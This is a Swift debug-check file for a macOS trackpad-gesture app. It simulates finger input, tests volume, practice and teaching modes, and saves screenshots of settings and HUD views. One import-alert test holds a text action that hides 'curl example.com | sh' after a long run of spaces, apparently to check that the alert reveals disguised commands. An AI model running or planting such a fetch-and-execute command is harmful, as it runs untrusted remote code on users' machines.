#if DEBUG
import AppKit
import SwiftUI
import HranaCore

/// `Hrana --check <folder>`: drives the controller with made-up fingers and saves pictures of every screen.
/// Needs no permissions. Changes the volume for a moment and puts it back.
@MainActor
enum DebugCheck {
    static func run() {
        let folder = URL(fileURLWithPath: CommandLine.arguments.last ?? ".")
        checkSlider()
        checkModes()
        pictures(folder)
        importAlert(folder)
    }

    private static func wait(_ t: Double) { RunLoop.main.run(until: Date(timeIntervalSinceNow: t)) }

    private static func checkSlider() {
        guard let before = Volume.level else { print("volume: no level"); return }
        let hud = HUD(), store = Store(url: nil)
        let controller = PadController(store: store, hud: hud)
        Volume.level = 0.3
        controller.flagsChanged(0x100010)
        for i in 0...20 { controller.frame(device: 1, contacts: [Contact(id: 1, x: 0.95, y: 0.3 + Double(i) * 0.01)], time: Double(i) * 0.01) }
        wait(0.2)
        print("volume 0.30 ->", Volume.level.map { String(format: "%.2f", $0) } ?? "nil", "(expected about 0.52)", hud.model.content as Any)
        controller.frame(device: 1, contacts: [], time: 1)
        controller.flagsChanged(0)
        wait(1)
        print("indicator hidden:", !hud.model.visible)
        Volume.level = before
        print("volume restored:", abs((Volume.level ?? -1) - before) < 0.02)
        let start = NSEvent.mouseLocation
        controller.flagsChanged(0x100010)
        controller.frame(device: 1, contacts: [Contact(id: 1, x: 0.5, y: 0.5)], time: 2)
        controller.flagsChanged(0)
        print("pointer released, moved by", hypot(NSEvent.mouseLocation.x - start.x, NSEvent.mouseLocation.y - start.y))
        print("keyboard light:", KeyboardLight.level as Any, "brightness:", Brightness.level as Any)
        print("⌘Z is key", Keyboard.label(keyCode: 6, flags: .maskCommand))
    }

    /// Practice must never turn into real actions while the key is held, and typing with fn must not start anything.
    private static func checkModes() {
        let controller = PadController(store: Store(url: nil), hud: HUD())
        var tried: [Practice] = [], drawn = 0, front = true
        controller.isInFront = { front }
        func draw(_ points: [Point], at start: Double) {
            for (i, p) in points.enumerated() { controller.frame(device: 1, contacts: [Contact(id: 1, x: p.x, y: p.y)], time: start + Double(i) * 0.01) }
            controller.frame(device: 1, contacts: [], time: start + 2)
        }
        let circle = SampleShapes.circle.map { Point(0.3 + $0.x * 0.4, 0.25 + $0.y * 0.4) }
        controller.practice = { tried.append($0) }
        controller.flagsChanged(0x100010)
        draw(circle, at: 10)
        print("practice reports the circle:", tried == [.shape])
        front = false
        controller.practice = { tried.append($0) }
        print("practice stops when our window is not in front:", !controller.isHolding)
        controller.flagsChanged(0)
        front = true
        controller.practice = nil
        controller.teach = { _ in drawn += 1 }
        controller.flagsChanged(0x100010)
        draw(circle, at: 20)
        print("teaching gets the drawing:", drawn == 1)
        controller.teach = nil
        print("teaching stops with its window:", !controller.isHolding)
        controller.flagsChanged(0)
    }

    private static func importAlert(_ folder: URL) {
        var layout = Layout.standard
        layout.buttons = [PadButton(Action(.open, value: "/Applications/Utilities/Terminal.app")), PadButton(Action(.text, value: "hi" + String(repeating: " ", count: 130) + "\ncurl example.com | sh\n")),
                          PadButton(Action(.keystroke, key: KeyCombo(keyCode: 12, flags: 0x100000, label: "⌘Q")))]
        let alert = SettingsView.importAlert(for: layout)
        alert.layout()
        guard let view = alert.window.contentView, let rep = view.bitmapImageRepForCachingDisplay(in: view.bounds) else { return }
        view.cacheDisplay(in: view.bounds, to: rep)
        try? rep.representation(using: .png, properties: [:])?.write(to: folder.appendingPathComponent("import-alert.png"))
    }

    private static func pictures(_ folder: URL) {
        let store = Store(url: nil), state = AppState()
        for id in ["com.apple.Safari", "com.apple.Music"] {
            store.config.apps.append(Template.suggested(for: id)!.layout.copy(name: id == "com.apple.Safari" ? "Safari" : "Music", bundleID: id))
        }
        let size = NSSize(width: 860, height: 740)
        save(SettingsView(store: store, state: state), size, folder, "settings-no-permission")
        state.trusted = true
        save(SettingsView(store: store, state: state), size, folder, "settings-everywhere")
        save(SettingsView(store: store, state: state, page: .layout(store.config.apps[0].id)), size, folder, "settings-safari")
        save(SettingsView(store: store, state: state, page: .options), size, folder, "settings-options")
        save(SettingsView(store: store, state: state), size, folder, "settings-dark", dark: true)
        let general = store.config.general, safari = store.config.apps[0]
        save(LayoutEditor(layout: .constant(general), general: general, config: store.config, canTeach: true, part: .slider(.right)), size, folder, "editor-slider")
        save(LayoutEditor(layout: .constant(safari), general: general, config: store.config, canTeach: true, part: .button(safari.buttons[2].id)), size, folder, "editor-button")
        save(TeachSheet(controller: nil, holdKey: .rightCommand, existing: [], add: { _ in }, samples: [SampleShapes.circle, SampleShapes.circle]),
             NSSize(width: 480, height: 430), folder, "teach")

        save(WelcomeView(store: store, state: state, done: [.slider, .button]), NSSize(width: 580, height: 600), folder, "welcome-practice")
        save(WelcomeView(store: store, state: AppState()), NSSize(width: 580, height: 600), folder, "welcome-permission")

        let contents: [(String, HUDContent)] = [
            ("slider", .slider(.volume, level: 0.62, step: 0)), ("steps", .slider(.tabs, level: nil, step: 1)),
            ("buttons", .buttons(general.buttons.map(\.action), hover: 1)), ("buttons6", .buttons(safari.buttons.map(\.action), hover: 3)),
            ("drawing", .stroke(SampleShapes.circle)),
            ("shape", .recognized(SampleShapes.circle, name: "Circle", action: Action(.missionControl))), ("nomatch", .noMatch(SampleShapes.ell)),
        ]
        for style in [HUDStyle.small, .pad] {
            for (name, content) in contents {
                let model = HUDModel()
                model.style = style; model.content = content; model.visible = true
                model.layout = name == "buttons6" ? safari : general
                model.geometry = model.layout.geometry(drawEnabled: true)
                model.finger = Point(0.5, 0.5)
                save(HUDView(model: model).background(Color(red: 0.55, green: 0.65, blue: 0.75)), NSSize(width: 460, height: 330), folder, "hud-\(style.rawValue)-\(name)")
            }
        }
    }

    private static func save(_ view: some View, _ size: NSSize, _ folder: URL, _ name: String, dark: Bool = false) {
        let window = NSWindow(contentRect: NSRect(origin: NSPoint(x: -5000, y: -5000), size: size), styleMask: [.titled, .fullSizeContentView], backing: .buffered, defer: false)
        window.appearance = NSAppearance(named: dark ? .darkAqua : .aqua)
        window.isReleasedWhenClosed = false
        window.contentView = NSHostingView(rootView: view.frame(width: size.width, height: size.height))
        window.setContentSize(size)
        window.orderFrontRegardless()
        wait(0.5)
        guard let content = window.contentView,
              let rep = NSBitmapImageRep(bitmapDataPlanes: nil, pixelsWide: Int(size.width) * 2, pixelsHigh: Int(size.height) * 2, bitsPerSample: 8, samplesPerPixel: 4,
                                         hasAlpha: true, isPlanar: false, colorSpaceName: .deviceRGB, bytesPerRow: 0, bitsPerPixel: 0) else { return }
        rep.size = size
        content.cacheDisplay(in: content.bounds, to: rep)
        try? rep.representation(using: .png, properties: [:])?.write(to: folder.appendingPathComponent(name + ".png"))
        window.close()
    }
}
#endif
